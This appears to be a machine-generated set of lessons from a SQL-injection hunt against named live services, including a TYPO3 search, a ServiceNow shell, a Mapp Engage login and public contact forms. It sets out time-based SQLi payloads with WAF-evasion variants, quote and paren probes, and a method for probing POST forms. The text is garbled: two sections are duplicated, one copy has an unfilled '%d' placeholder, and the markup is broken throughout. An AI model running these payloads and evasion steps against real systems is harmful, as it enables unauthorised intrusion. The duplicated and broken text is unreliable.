**AND THE THIRD:  **THE PAGE LENGTH TRACKS **THE RESULT SET**,  **NOT THE PAYLOAD** --  **SO THE
TERMS WITH **NO SQL METACHARACTER** RETURN **THE CONTROL PLUS EXACTLY THE ECHO**,  **WHILE THE
TERMS WITH A QUOTE RETURN A **DIFFERENT RESULT SET**.  **THAT IS A **SEARCH**,  **NOT A DATABASE.**

**AND THE RULE:  **BEFORE SWEEPING A REFLECTING SURFACE WITH THE LADDER,  **FIND OUT WHETHER IT
REFLECTS**  --  **IF IT DOES,  **RUN THE NULL CONTROL FIRST.**

### L-SYNTAXERROR — RUN THE CHEAPEST DECISIVE TEST FIRST: A SINGLE QUOTE AND AN UNBALANCED PAREN

**THE HUNT-SQLI SKILL'S OWN FIRST STEP IS "**CONFIRM INJECTION: SEND A SINGLE `'` AND LOOK FOR A DB
ERROR**."  **AND THE HUNT KEPT REACHING FOR THE **SHAPE LADDER** INSTEAD  --  **WHICH COSTS
**SEVEN** REQUESTS PER SHAPE,  **CANNOT** DISTINGUISH "THE SERVER CHANGED ITS ANSWER" FROM "THE
INJECTION WORKED" ON A REFLECTING SURFACE AT ALL,  **AND IS **THE WRONG ORDER**.**

**THE TWO-REQUEST TEST,  AND IT IS **DECISIVE** IN BOTH DIRECTIONS:**

| the probe | if the parameter reaches a SQL parser | if it does not |
|---|---|---|
| `X'` | **A DB ERROR** or a 500 -- the string is unterminated | **NOTHING** -- the value is data |
| `X' AND (` | **A DB ERROR** -- the parenthesis is unbalanced | **NOTHING** |

**AND THE MEASUREMENT ON THE TYPO3 SEARCH:  **NEITHER PRODUCED A DATABASE SIGNATURE NOR A **500**,
**ON EITHER HOST,  **ACROSS SEVEN MALFORMED TERMS**  --  **WHILE THE PARAMETER **DEMONSTRABLY**
REACHED THE APPLICATION**  --  **THE VALUE CAME BACK IN THE FORM AND CHANGED THE RESULT SET.**

**AND THE ORDER MATTERS FOR THE COST,  TOO:  **THE TWO-REQUEST TEST IS **CHEAP** AND **DECISIVE**;
**THE LADDER IS **EXPENSIVE** AND **AMBIGUOUS** ON A REFLECTING SURFACE.  **RUN THE CHEAP ONE
FIRST.**

**AND THE GENERAL FORM:  **A PARAMETER THAT PRODUCES **NO** ERROR ON **EITHER** MALFORMED PROBE IS
**STRONG** EVIDENCE THAT IT NEVER REACHED A SQL PARSER  --  **AND THAT IS A **PROVEN NEGATIVE**,
**NOT A VOID,  **BECAUSE THE PARAMETER'S REACH WAS DEMONSTRATED BY THE REFLECTION.**

### L-MARKERINPAYLOAD — THE MARKER MUST BE **IN** THE PAYLOAD

**THE HUNT'S ECHO STRIPPER TAKES THE MARKER AND THE PAYLOADS AND REMOVES EVERY SPELLING OF THEM
FROM THE BODY,  **SO THAT A REGION WHICH IS NOTHING BUT THE ECHO NEVER EXISTS.**  **AND A PROBE
THAT PASSED THE MARKER **ONLY** IN THE ARBITER'S `mk` ARGUMENT  --  **WHILE THE PAYLOAD WAS BUILT
FROM SOMETHING ELSE**  --  **STRIPS **NOTHING**,  **AND THE ARBITER THEN COMPARES TWO WHOLE PAGES
INCLUDING EVERY HASH AND EVERY PER-QUERY TOKEN.**

**THE MARKER IS **THE IDENTIFIER** OF THE ECHO.  **IF IT IS NOT IN THE PAYLOAD,  **THERE IS NO
ECHO TO STRIP**,  **AND EVERY DIFFERENCE THE PAYLOAD CAUSES IS **A DIFFERENCE IN THE RECORD.**

**AND THE HARDER FORM OF THE SAME RULE,  WHICH IS WORTH A SEPARATE MENTION:  **THE MARKER MUST BE
IN **EVERY** SHAPE.**  **A LADDER WHOSE FIRST SHAPE CARRIES THE MARKER AND WHOSE SECOND DOES NOT
WILL STRIP ONE HALF'S ECHO AND NOT THE OTHER'S,  **AND THAT ALONE PRODUCES A DIFFERENTIAL.**

**AND THE ROBUST FORM,  WHICH IS BETTER THAN ANY FIXED LIST OF SPELLINGS:  **STRIP **THE TOKEN
AROUND** EVERY MARKER OCCURRENCE.**  **THE MARKER IS ALPHANUMERIC,  **SO IT IS **NEVER** ESCAPED**,
**AND EVERY SPELLING OF THE PAYLOAD **CONTAINS** IT  --  **INCLUDING PHP'S `&#039;`,  WHICH IS
**NOT** IN ANY FIXED LIST OF ESCAPINGS**  --  **SO A REGEX THAT MATCHES THE **TOKEN** (A RUN OF
NON-WHITESPACE,  **OR** AN HTML TAG) **CONTAINING** THE MARKER,  **AND REPLACES THE WHOLE TOKEN,
**REMOVES EVERY ESCAPING DIALECT AT ONCE.**

---

### L-SELFSAME — SEND THE SAME PAYLOAD TWICE. IT IS THE CHEAPEST AND STRICTLY STRONGEST GATE IN THE WHOLE CLASS.

**THE REPLAY GATE SENDS THE **PAIR** TWICE AND ASKS "DOES IT DIFFER AGAIN?"**  **AND THAT PROVES
**REPRODUCIBILITY** --  **NOT **CAUSATION**.**  **AND ON A SURFACE WITH A **RANDOM** PER-REQUEST
VALUE,  **EVERY** PAIR DIFFERS,  **SO THE REPLAY ALWAYS "CONFIRMS" IT AND PROVES NOTHING.**

**THE STRICTLY STRONGER GATE IS ONE REQUEST CHEAPER AND ONE IDEA SIMPLER:**

> **SEND **THE SAME PAYLOAD TWICE** AND COMPARE **THE TWO RESPONSES** TO **EACH OTHER**.**
>
> **IF THE SAME PAYLOAD GIVES **TWO** DIFFERENT BODIES,  **THE SURFACE VARIES PER REQUEST AND NO
> PAIR ON IT CAN BE ADJUDICATED**  --  **AND THE ROW IS A **VOID**,  NOT A DIFFERENTIAL.**

**AND IT IS DECISIVE IN BOTH DIRECTIONS:  **A STABLE SURFACE GIVES **TWO** IDENTICAL BODIES,  **AND
A REAL DIFFERENTIAL SURVIVES.**

**AND THE MEASUREMENT THAT PROVED IT:  **ON THE SERVICENOW SPA SHELL,  **THE SAME PAYLOAD CAME BACK
**21 330** BYTES **AND** 21 330 BYTES  --  **THE SAME LENGTH AND **DIFFERENT** CONTENT.**  **AND THE
TWO **BENIGN** CONTROL VALUES ALSO DIFFERED.**  **A SURFACE THAT CHANGES ITS CONTENT WITHOUT
CHANGING ITS LENGTH HAS A **RANDOM** VALUE IN IT,  **AND **20** OF THE CLASSIC PROBE'S REMAINING
DIFFERENTIALS CAME BACK `VOID-UNSTABLE` ON THIS TEST.**

**AND WHY THE ARBITER'S MASKING DID NOT CATCH IT:  **ITS HEX PATTERNS REQUIRE **SIXTEEN** CONSECUTIVE
HEX CHARACTERS,  **AND THE SHELL'S TOKENS ARE **MIXED CASE** WITH SHORT RUNS  --  **SO THE MASK NEVER
FIRED.**  **THE SAME-PAYLOAD-TWICE TEST IS **STRUCTURAL** AND DOES NOT DEPEND ON KNOWING THE NOISE'S
SHAPE AT ALL.**

**AND THE COST:  **TWO** REQUESTS PER SHAPE,  **AND IT RUNS **BEFORE** ANY COMPARISON.**

**AND THE RULE:  **A STABILITY GATE MUST ASK **"IS THIS SURFACE EVEN STABLE?"**  **AND THE CHEAPEST
WAY TO ASK IS TO **ASK THE SAME QUESTION TWICE**.**

### L-ESCAPEDLENGTH — THE NULL CONTROL MUST COMPARE **THE ESCAPED** LENGTHS, NOT **THE RAW** ONES

**A SURFACE THAT REFLECTS ITS INPUT **ESCAPES** IT,  **AND **THE ESCAPE CHANGES **THE LENGTH**.**

**THE MEASURED CASE:  **THE HOST HTML-ESCAPES ITS REFLECTION,  **AND **ONE** APOSTROPHE BECOMES
**SIX** CHARACTERS  --  **`&#039;`**  --  **SO THE REFLECTION IS **FIVE** BYTES LONGER EVEN THOUGH
**THE VALUE** IS THE SAME LENGTH.**  **AND A "SAME-LENGTH" NULL CONTROL PRODUCED A **FIVE-BYTE**
RESPONSE DIFFERENCE  --  **WHICH LOOKED EXACTLY LIKE A DIFFERENTIAL.**

**THE PROOF,  **AND IT IS **PERFECTLY LINEAR**:  **THE RESPONSE LENGTH IS EXACTLY `9068 + the
escaped length` ON ONE HOST AND `4038 + the escaped length` ON ANOTHER**  --  **AND THE MEASUREMENT
SHOWED **15 → 9 083**,  **19 → 9 087**,  **20 → 9 088**,  **24 → 9 092**,  **WITH A DOUBLE QUOTE
(`&quot;`, ALSO SIX CHARACTERS) GIVING EXACTLY THE SAME LENGTH AS THE APOSTROPHE.**

**AND THE RULES THAT FALL OUT:**
  1. **THE NULL CONTROL MUST COMPARE **THE **ESCAPED** LENGTHS**  --  **NOT **THE **RAW** ONES.**
  2. **AND THE STRONGEST FORM OF THE CONTROL IS **THE LINEARITY** ITSELF:  **SEND VALUES OF
     **SEVERAL** DIFFERENT ESCAPED LENGTHS AND CHECK THAT THE RESPONSE LENGTH **FOLLOWS** IT.**
     **A DIFFERENTIAL THAT IS A **LINEAR FUNCTION** OF **THE VALUE'S OWN LENGTH** IS **THE ECHO**,
     **AND NOT AN INJECTION.**
  3. **AND THE ROBUST CONTROL IS **ONE** THAT DOES **NOT** DEPEND ON THE ESCAPING AT ALL:  **STRIP THE
     ECHO FROM **BOTH** BODIES AND COMPARE **THE RESIDUAL**  --  **WHICH IS EXACTLY WHAT THE
     ARBITER'S `strip_echo` DOES,  **PROVIDED **THE MARKER IS **IN THE PAYLOAD** (L-MARKERINPAYLOAD).**

**AND THE ESCAPING DIALECTS THAT MUST BE IN ANY FIXED LIST,  BESIDES THE OBVIOUS ONES:  **PHP's
`&#039;`**,  **`&#39;`**,  **`&apos;`**,  **`&quot;`**,  **and Python's `&#x27;`**  --  **and the
MARKER IS ALPHANUMERIC,  **SO IT IS **NEVER** ESCAPED**,  **WHICH IS WHY STRIPPING **THE TOKEN
AROUND** THE MARKER HANDLES **EVERY** DIALECT AT ONCE.**

---

### L-SELFSAME — SEND THE SAME PAYLOAD TWICE. IT IS THE CHEAPEST AND STRICTLY STRONGEST GATE IN THE WHOLE CLASS.

**THE REPLAY GATE SENDS THE **PAIR** TWICE AND ASKS "DOES IT DIFFER AGAIN?"**  **AND THAT PROVES
**REPRODUCIBILITY** --  **NOT **CAUSATION**.**  **AND ON A SURFACE WITH A **RANDOM** PER-REQUEST
VALUE,  **EVERY** PAIR DIFFERS,  **SO THE REPLAY ALWAYS "CONFIRMS" IT AND PROVES NOTHING.**

**THE STRICTLY STRONGER GATE IS ONE REQUEST CHEAPER AND ONE IDEA SIMPLER:**

> **SEND **THE SAME PAYLOAD TWICE** AND COMPARE **THE TWO RESPONSES** TO **EACH OTHER**.**
>
> **IF THE SAME PAYLOAD GIVES **TWO** DIFFERENT BODIES,  **THE SURFACE VARIES PER REQUEST AND NO
> PAIR ON IT CAN BE ADJUDICATED**  --  **AND THE ROW IS A **VOID**,  NOT A DIFFERENTIAL.**

**AND IT IS DECISIVE IN BOTH DIRECTIONS:  **A STABLE SURFACE GIVES **TWO** IDENTICAL BODIES,  **AND
A REAL DIFFERENTIAL SURVIVES.**

**AND THE MEASUREMENT THAT PROVED IT:  **ON THE SERVICENOW SPA SHELL,  **THE SAME PAYLOAD CAME BACK
**21 330** BYTES **AND** 21 330 BYTES  --  **THE SAME LENGTH AND **DIFFERENT** CONTENT.**  **AND THE
TWO **BENIGN** CONTROL VALUES ALSO DIFFERED.**  **A SURFACE THAT CHANGES ITS CONTENT WITHOUT
CHANGING ITS LENGTH HAS A **RANDOM** VALUE IN IT,  **AND **%d** OF THE CLASSIC PROBE'S REMAINING
DIFFERENTIALS CAME BACK `VOID-UNSTABLE` ON THIS TEST.**

**AND WHY THE ARBITER'S MASKING DID NOT CATCH IT:  **ITS HEX PATTERNS REQUIRE **SIXTEEN** CONSECUTIVE
HEX CHARACTERS,  **AND THE SHELL'S TOKENS ARE **MIXED CASE** WITH SHORT RUNS  --  **SO THE MASK NEVER
FIRED.**  **THE SAME-PAYLOAD-TWICE TEST IS **STRUCTURAL** AND DOES NOT DEPEND ON KNOWING THE NOISE'S
SHAPE AT ALL.**

**AND THE COST:  **TWO** REQUESTS PER SHAPE,  **AND IT RUNS **BEFORE** ANY COMPARISON.**

**AND THE RULE:  **A STABILITY GATE MUST ASK **"IS THIS SURFACE EVEN STABLE?"**  **AND THE CHEAPEST
WAY TO ASK IS TO **ASK THE SAME QUESTION TWICE**.**

### L-ESCAPEDLENGTH — THE NULL CONTROL MUST COMPARE **THE ESCAPED** LENGTHS, NOT **THE RAW** ONES

**A SURFACE THAT REFLECTS ITS INPUT **ESCAPES** IT,  **AND **THE ESCAPE CHANGES **THE LENGTH**.**

**THE MEASURED CASE:  **THE HOST HTML-ESCAPES ITS REFLECTION,  **AND **ONE** APOSTROPHE BECOMES
**SIX** CHARACTERS  --  **`&#039;`**  --  **SO THE REFLECTION IS **FIVE** BYTES LONGER EVEN THOUGH
**THE VALUE** IS THE SAME LENGTH.**  **AND A "SAME-LENGTH" NULL CONTROL PRODUCED A **FIVE-BYTE**
RESPONSE DIFFERENCE  --  **WHICH LOOKED EXACTLY LIKE A DIFFERENTIAL.**

**THE PROOF,  **AND IT IS **PERFECTLY LINEAR**:  **THE RESPONSE LENGTH IS EXACTLY `9068 + the
escaped length` ON ONE HOST AND `4038 + the escaped length` ON ANOTHER**  --  **AND THE MEASUREMENT
SHOWED **15 → 9 083**,  **19 → 9 087**,  **20 → 9 088**,  **24 → 9 092**,  **WITH A DOUBLE QUOTE
(`&quot;`, ALSO SIX CHARACTERS) GIVING EXACTLY THE SAME LENGTH AS THE APOSTROPHE.**

**AND THE RULES THAT FALL OUT:**
  1. **THE NULL CONTROL MUST COMPARE **THE **ESCAPED** LENGTHS**  --  **NOT **THE **RAW** ONES.**
  2. **AND THE STRONGEST FORM OF THE CONTROL IS **THE LINEARITY** ITSELF:  **SEND VALUES OF
     **SEVERAL** DIFFERENT ESCAPED LENGTHS AND CHECK THAT THE RESPONSE LENGTH **FOLLOWS** IT.**
     **A DIFFERENTIAL THAT IS A **LINEAR FUNCTION** OF **THE VALUE'S OWN LENGTH** IS **THE ECHO**,
     **AND NOT AN INJECTION.**
  3. **AND THE ROBUST CONTROL IS **ONE** THAT DOES **NOT** DEPEND ON THE ESCAPING AT ALL:  **STRIP THE
     ECHO FROM **BOTH** BODIES AND COMPARE **THE RESIDUAL**  --  **WHICH IS EXACTLY WHAT THE
     ARBITER'S `strip_echo` DOES,  **PROVIDED **THE MARKER IS **IN THE PAYLOAD** (L-MARKERINPAYLOAD).**

**AND THE ESCAPING DIALECTS THAT MUST BE IN ANY FIXED LIST,  BESIDES THE OBVIOUS ONES:  **PHP's
`&#039;`**,  **`&#39;`**,  **`&apos;`**,  **`&quot;`**,  **and Python's `&#x27;`**  --  **and the
MARKER IS ALPHANUMERIC,  **SO IT IS **NEVER** ESCAPED**,  **WHICH IS WHY STRIPPING **THE TOKEN
AROUND** THE MARKER HANDLES **EVERY** DIALECT AT ONCE.**

### L-NAMEDPLACEHOLDERS — A LONG POSITIONAL FORMAT CALL IS A TRAP. COUNT THE PLACEHOLDERS, OR USE NAMES.

**THE GENERATORS THAT WRITE THE EVIDENCE SECTIONS FILL THEIR PLACEHOLDERS **POSITIONALLY**  --
**AND THE PROSE IS **LONG** AND **THE ARGUMENT LIST IS **LONG**,  **SO ADDING ONE PLACEHOLDER
WITHOUT ADDING ONE ARGUMENT RAISES A `StopIteration` DEEP INSIDE THE FORMATTER**  --  **WHICH IS
AT LEAST **LOUD**,  **BUT ADDING ONE ARGUMENT WITHOUT ONE PLACEHOLDER IS **SILENT**:  **EVERY
VALUE AFTER IT SHIFTS BY ONE AND THE SECTION IS WRONG WITHOUT ANY ERROR AT ALL.**

**AND THIS BIT **FOUR** TIMES IN ONE SESSION**,  **AND ONCE IT PUT **THE WRONG TABLE** IN A
SECTION**  --  **THE CONTROLS TABLE LANDED IN THE PATH-SEGMENT TABLE'S PLACEHOLDER**  --  **AND THE
ONLY THING THAT CAUGHT IT WAS **THE TABLE LINTER** COMPLAINING THAT A ROW HAD **FOUR** CELLS AND
THE HEADER HAD **THREE**.**

**SO THE RULES:**
  1. **COUNT THE PLACEHOLDERS AND THE ARGUMENTS,  **AND MAKE THE GENERATOR **ASSERT** THAT THEY
     MATCH**  --  **BEFORE** IT WRITES ANYTHING.**
  2. **OR USE **NAMED** PLACEHOLDERS**  --  **`%(the_hosts)d`**  --  **SO A MISSING ONE IS A
     `KeyError` AND A REPEATED ONE IS IMPOSSIBLE.**
  3. **AND RUN **THE TABLE LINTER** AFTER EVERY GENERATOR**  --  **IT IS THE ONLY THING THAT CATCHES
     A VALUE THAT LANDED IN THE WRONG PLACEHOLDER**,  **BECAUSE A MISALIGNED TABLE HAS THE **WRONG
     NUMBER OF CELLS**  --  **AND A MISALIGNED PROSE NUMBER IS **SILENT**.**

**AND THE PROSE RULE THAT FALLS OUT OF IT:  **THE `%` OPERATOR IS **THE WRONG TOOL** FOR PROSE
THAT CONTAINS **LITERAL PERCENT SIGNS** (`%2527`,  `%09`,  `%0a`)  --  **IT MISALIGNS SILENTLY WHEN
A PLACEHOLDER IS ADDED OR REMOVED**  --  **AND THE FIX IS A **POSITIONAL** FORMATTER THAT SUBSTITUTES
**IN ORDER**  --  **WHICH IS WHAT THE HUNT'S GENERATORS NOW USE.**
---

### L-CONSTANTSURFACE — A SURFACE THAT ANSWERS THE SAME BYTES FOR EVERY VALUE HAS NO DIFFERENTIAL TO CARRY

**A SURFACE THAT ANSWERS **ONE** DISTINCT RESPONSE FOR EVERY VALUE --  **THE SAME STATUS,  **THE SAME
LENGTH,  **THE SAME BODY**  --  **CANNOT BE ADJUDICATED BY **THE BOOLEAN CLASS AT ALL**,  **AND **IT IS
NOT A NEGATIVE,  **AND **IT IS NOT EVEN A VOID**  --  **IT IS A SURFACE WHERE THE BOOLEAN CLASS **HAS
NOTHING TO COMPARE**,  **AND **THE ESTATE'S "ZERO DIFFERENTIALS" VERDICT FOR IT IS **A VACUOUS ZERO**
**THAT LOOKS LIKE A CLEAN ONE.**

**THIS WAS MEASURED TWICE IN ONE ROUND,  **AND **THE TWO SURFACES ARE **COMPLETELY DIFFERENT
APPLICATIONS**:**

| the surface | what it answers | the boolean class | the clock class |
|---|---|---|---|
| **`/check_access_key`** (a session-key lookup) | **one** 380-byte 404 for **28** key formats | **vacuous** -- **there is nothing to compare** | **closed** -- **5** sleep shapes x **8** rounds, the median delta **+0.01 s** at worst |
| **`/a/publicActions/contactForm`** (a **POST**) | **one** 119-byte `{"status":"success"}` for **every** value | **vacuous** -- **the form is accepted and the reply is constant** | **closed** -- **6** sleep shapes, the elapsed stayed between **0.68 s** and **0.76 s** |

**SO THE RULE IS THREE-PART:**
  1. **IF THE SURFACE IS CONSTANT,  **THE BOOLEAN CLASS **CANNOT** BE ADJUDICATED**  --  **AND **THAT IS
     NOT A NEGATIVE,  **AND **IT MUST BE **LABELLED** AS SUCH**  --  **NOT COUNTED AS A PASS.**
  2. **THE TIME-BASED CLASS **MUST BE SENT BEFORE THE CLASS IS CLOSED**  --  **BECAUSE **IT IS **THE
     ONLY** VECTOR THAT WORKS ON A CONSTANT SURFACE**,  **AND **THE BOOLEAN CLASS IS **THE ONE THAT
     CANNOT SEE IT.**
  3. **AND THE CLOCK CLASS IS **CHEAP ON A CONSTANT SURFACE**:  **THE SIGNAL IS **SECONDS** AGAINST
     **MILLISECONDS**,  **SO **ONE REQUEST PER SHAPE SETTLES IT**  --  **AND **THAT MATTERS BECAUSE **A
     SUCCESSFUL POST IS **A REAL ENQUIRY**  --  **AND **THE COMPANY'S INBOX IS **NOT THE TESTER'S TO
     SPAM.**

### L-EDGE502 — A 502 "PROXY ERROR" IS THE EDGE DYING, NOT THE APPLICATION ANSWERING

**THE PAGE SAYS:  `502 Proxy Error -- The proxy server received an invalid response from an upstream
server.`  **AND **THAT IS **THE EDGE'S OWN** ERROR PAGE**,  **NOT THE APPLICATION'S** --  **AND **THE
HUNT HAS ALREADY MET THIS CLASS IN ANOTHER FORM**  (**THE EDGE'S BLOCK PAGE AGAINST THE APPLICATION'S
PAGE**).**

**AND THE TWO HALVES **BOTH** ANSWERING IT IS **THE DANGEROUS CASE**,  **BECAUSE **A PAIR THAT COMES
FROM THE SAME 502 PAGE **IS** COMPARABLE --  **AND **THE COMPARISON SAYS "IDENTICAL"  --  **AND **THE
VERDICT LOOKS LIKE **A CLEAN NEGATIVE**  --  **WHEN IN FACT **THE APPLICATION NEVER ANSWERED**.**

**SO THE RULE:  **A **502** FROM THE EDGE IS **A VOID**,  **NOT CLEAN**  --  **AND **THE CLASS IS ONLY
CLOSED WHEN **A LATER, UNBLOCKED SHAPE** (THE CLOCK CLASS, OR THE OBFUSCATION FAMILY) ALSO COMES BACK
EMPTY.**

**AND THE MEASURED INSTANCE:  **ON THE MAPP ENGAGE LOGIN,  **THE SINGLE QUOTE ANSWERED **200** AND THE
BOOLEAN PAIR ANSWERED **502**  --  **AND **THE PAIR WAS **NOT** COMPARABLE**  --  **AND **THE CLASS WAS
CLOSED WITH **THE CLOCK CLASS**,  **NOT** WITH THE BOOLEAN ONE.**

### L-WAFVOID — A WAF-BLOCKED SHAPE IS A VOID, NOT A NEGATIVE, AND THE LADDER MUST CONTINUE PAST IT

**THIS IS THE SHAPE LADDER'S OWN RULE,  **AND **IT HAS A NEW INSTANCE.**  **ON THE MAPP ENGAGE LOGIN,
THE BOOLEAN SHAPES WERE **KILLED BY THE EDGE** (THE **502**),  **AND **THE CLASS WAS **NOT** CLOSED
THERE  --  **THE LADDER CONTINUED**  **WITH THE OBFUSCATION FAMILY**:**

| the shape | the answer |
|---|---|
| `x' AND SLEEP(6)-- -` | `200`  --  **no delay** |
| `x'/**/AND/**/SLEEP(6)-- -` | **`502`**  --  **the edge killed it** |
| `x'\tAND\tSLEEP(6)-- -` | `200`  --  **no delay** |
| `x'\nAND\nSLEEP(6)-- -` | `200`  --  **no delay** |
| `x%2527%2520AND%2520SLEEP(6)--%2520-` | `200`  --  **no delay** |
| `x' AND (SELECT SLEEP(6))-- -` | `200`  --  **no delay** |
| `x' UNION SELECT SLEEP(6)-- -` | **`502`**  --  **the edge killed it** |
| `12345 AND SLEEP(6)` | `200`  --  **no delay** |
| `x' AND BENCHMARK(10000000,MD5('a'))-- -` | `200`  --  **no delay** |

**AND **THE RESULT:  **THE **MEDIAN** DELTA WAS AT MOST **+0.12 s** AGAINST A **6 s** SLEEP  --  **SO
**BOTH** THE BOOLEAN CLASS **AND** THE CLOCK CLASS ARE **CLOSED** ON THAT PARAMETER**  --  **AND **THE
CLOSURE IS **A PROOF**  --  **AND **IT TOOK **NINE** SHAPES TO GET IT.**

### L-CSRFSESSION — A CSRF TOKEN IS AN IDENTITY, AND AN IDENTITY TRAVELS IN THE SESSION COOKIE

**THE PUBLIC CONTACT FORM ANSWERED `{"status":"error","title":"Security Error","body":"Invalid
security token. Please refresh the page and try again."}`  --  **FOR EVERY VALUE**  --  **INCLUDING THE
BENIGN CONTROL.**  **AND **THE FIRST PROBE HAD ALREADY SENT **THE LIVE TOKEN**,  **READ FROM THE PAGE**
--  **AND **IT WAS **STILL** REJECTED.**

**AND THE REASON:  **THE HOMEPAGE SETS A `PHPSESSID`,  **AND **THE TOKEN IS BOUND TO THAT SESSION**  --
**AND **THE POST CARRIED NO COOKIE**,  **SO **THE SERVER HAD NO SESSION TO MATCH THE TOKEN AGAINST.**

**AND THE FIX IS ONE LINE:  **ONE COOKIE JAR,  **AND **THE PAGE AND THE POST BOTH THROUGH IT**  --  **AND
**THE DECIDER IS **WHETHER THE "Security Error" GOES AWAY**  --  **BECAUSE **UNTIL IT GOES, **EVERY
PROBE IS A VOID**  --  **AND **A VOID IS NOT A NEGATIVE**  --  **AND **THE HUNT HAS BEEN BURNED BY THAT
BEFORE.**

**AND THE GENERAL FORM:  **WHERE THE IDENTITY TRAVELS IS A SEPARATE AXIS FROM WHAT THE IDENTITY IS.**
**A TOKEN IS AN IDENTITY,  **SO IT TRAVELS IN EVERY CARRIER THE SERVER READS**  --  **THE BODY,  **THE
COOKIE,  **THE HEADER**  --  **AND **PROBING **ONE** CARRIER AND CONCLUDING "THE GATE IS THERE" IS
**WRONG** UNLESS **EVERY** CARRIER WAS TRIED.**

### L-FORMVALIDATION — A PUBLIC FORM'S OWN VALIDATION ERROR ENUMERATES ITS FIELDS

**THE CONTACT FORM'S FIRST COMPLETE POST CAME BACK WITH **THE LIST OF THE MISSING FIELDS**:
`Salutation is required<br>Company is required<br>First Name is required<br>Last Name is required<br>
Email is required<br>Country is required<br>Message is required<br>Consent is required<br>Invalid email
format<br>Consent is required`.**

**AND THAT LIST **IS THE FORM'S OWN VOCABULARY**  --  **AND **IT IS **FREE**  --  **AND **IT IS **THE
FASTEST** WAY TO LEARN A FORM'S SHAPE**  --  **AND **THE HARVEST'S VERSION OF IT **MISSED **TWO** FIELDS
(`contact_salutation`, `contact_message`)  **BECAUSE **THEY ARE **A `<select>` AND **A `<textarea>`**,
**AND **THE HARVEST ONLY READ `<input>`S.**

**SO THE RULE:  **WHEN A FORM REFUSES A POST,  **READ THE REFUSAL**  --  **IT IS A FIELD LIST**  --  **AND
**FILL IT**  --  **AND **THEN THE POST **REACHES THE STORAGE LAYER**,  **AND **THE PROBE BECOMES
REAL.**

**AND THE CONSEQUENCE FOR THE HUNT:  **A FORM THAT **ACCEPTS** **A POST IS **THE POST-BODY VECTOR**  --
**AND **THE ESTATE'S SQLi SWEEP IS **GET-ONLY**,  **SO **THIS IS **A CLASS THE SWEEP **CANNOT** REACH.**

### L-POSTBODY — A GET-ONLY SWEEP CANNOT REACH THE POST BODY, AND THE POST BODY HAS ITS OWN VOID TAXONOMY

**THE ESTATE'S SQLi SWEEP IS **GET-ONLY**,  **AND **THE POST BODY IS **A SEPARATE VECTOR CLASS**  --
**AND **IT COMES WITH **ITS OWN GATES**,  **IN ORDER:**
  1. **THE ROUTE**  --  **THE FORM'S OWN ACTION**  --  **AND **NOT A PATH THE CROSS PRODUCT GUESSED.**
  2. **THE CSRF TOKEN**  --  **AND **IT IS **BOUND TO THE SESSION**  --  **SEE L-CSRFSESSION.**
  3. **THE VALIDATION**  --  **AND **UNTIL EVERY FIELD IS FILLED, **THE VALUE NEVER REACHES THE
     HANDLER**  --  **SEE L-FORMVALIDATION.**
  4. **AND THEN THE VALUE IS STORED**  --  **AND **THE RESPONSE IS **A CONSTANT**  --  **AND **THE
     BOOLEAN CLASS IS VACUOUS**  --  **AND **ONLY THE CLOCK REMAINS**  --  **SEE L-CONSTANTSURFACE.**

**AND THE DISCIPLINE THE POST BODY ADDS:  **EVERY SUCCESSFUL SUBMISSION IS **A REAL ENQUIRY**  --  **SO
**RUN THE CHEAPEST DECISIVE TEST FIRST**  --  **A CONTROL AND **ONE SINGLE QUOTE**  --  **TWO REQUESTS
PER FIELD**  --  **AND **ONLY ESCALATE ON A FIELD THAT ACTUALLY CHANGED.**

### L-QUERYSTRINGROUTING — AN NGINX `location ~ \.php` RULE MATCHES THE QUERY STRING TOO

**A PARAMETER VALUE ENDING IN `.php` **CHANGES THE UPSTREAM**  --  **AND **THE 404 THAT COMES BACK IS
**FROM A DIFFERENT STACK**  --  **AND **IT LOOKS LIKE **AN LFI**  --  **AND **IT IS NOT.**

**AND THE MEASUREMENT,  **WHICH FITS EVERY SINGLE OBSERVATION**:**

| the value | the answer |
|---|---|
| `x`, `x.txt`, `x.js`, `x.css`, `x.html`, `x.json`, `x.xml`, `x.svg`, `x.jpg` | **`200`** --  **the identical page** |
| `x.php`, `nope.php`, `../config/app.php`, `../routes/web.php` | **`404`** --  **18 bytes, "Document Not Found"**  --  **THE SPRING BOOT BODY** |
| `x.php5`, `x.phar`, `x.PHP`, `x.php ` (trailing space) | **`200`** --  **the identical page** |
| ` x.php` (leading space) | **`404`** --  **the Spring Boot body** |

**AND THE EXPLANATION:  **NGINX'S `location ~` REGEX MATCHES **THE WHOLE REQUEST URI**,  **INCLUDING THE
QUERY STRING**  --  **SO `/?view=x.php` ENDS IN `.php` AND MATCHES THE PHP LOCATION**  --  **AND
**`/?view=x.php ` DOES NOT**  --  **AND **THE CASE SENSITIVITY EXPLAINS `x.PHP`.**

**AND THE DECIDER,  **WHICH IS **THE ONE THAT COSTS NOTHING**:  **THE PAGE IS **BYTE-IDENTICAL** FOR
EVERY OTHER VALUE**  --  **SO **IF A PARAMETER VALUE CHANGES THE UPSTREAM,  **THE VALUE IS NOT BEING
READ BY THE APPLICATION AT ALL**  --  **AND **THERE IS NO LFI.**

### L-APPLICATIONFIRST — READ THE APPLICATION BEFORE THE PROBE, OR THE PROBE IS GUESSING

**THE ROUND PRODUCED **SIX** CLASSES,  **AND **THE FIRST PROBE OF EACH **WAS **A GUESS**  --  **AND
**EVERY ONE OF THEM **WAS REPLACED BY A READ**  --  **AND **THE READS FOUND THE REAL VECTORS:**
  * **THE FORM'S OWN `(action, name)` COUPLE**  --  **AND **THE CROSS PRODUCT SENDS `?sysparm_query=` TO
    **A PATH THAT NEVER HAD IT**  --  **AND **THE DECLARED PAIRS GO IN **FIRST**.**
  * **THE STACK**  --  **FROM THE COOKIE NAME** (`sra_s` = **LARAVEL**, `JSESSIONID` = **JAVA**,
    `PHPSESSID` = **PHP**)  --  **AND **FROM THE SERVER HEADER** (`AmazonS3`, `OpenVPN-AS`, `nginx`).
  * **THE GATE**  --  **WHETHER THE FORM NEEDS A TOKEN,  **A SESSION,  **AND **A COMPLETE FIELD SET.**

**AND THE RULE:  **A PARAMETER NAME IS NOT A FINDING,  **AND **A PROBE SHAPE GUESSED FROM THE HARVEST
IS **A TICKET TO A VOID**  --  **AND **THE HARVEST'S **PARAMETER NAMES** ARE **THE STARTING POINT**,
**NOT **THE TEST.**

### L-CHARBYTE — `len(str)` IS CHARACTERS AND `len(bytes)` IS BYTES, AND A UTF-8 PAGE MAKES THEM DIFFER

**THE MEASUREMENT THAT LOOKED LIKE **A USER-AGENT NEGOTIATION**:  **THE SAME ASSET CAME BACK **299 979**
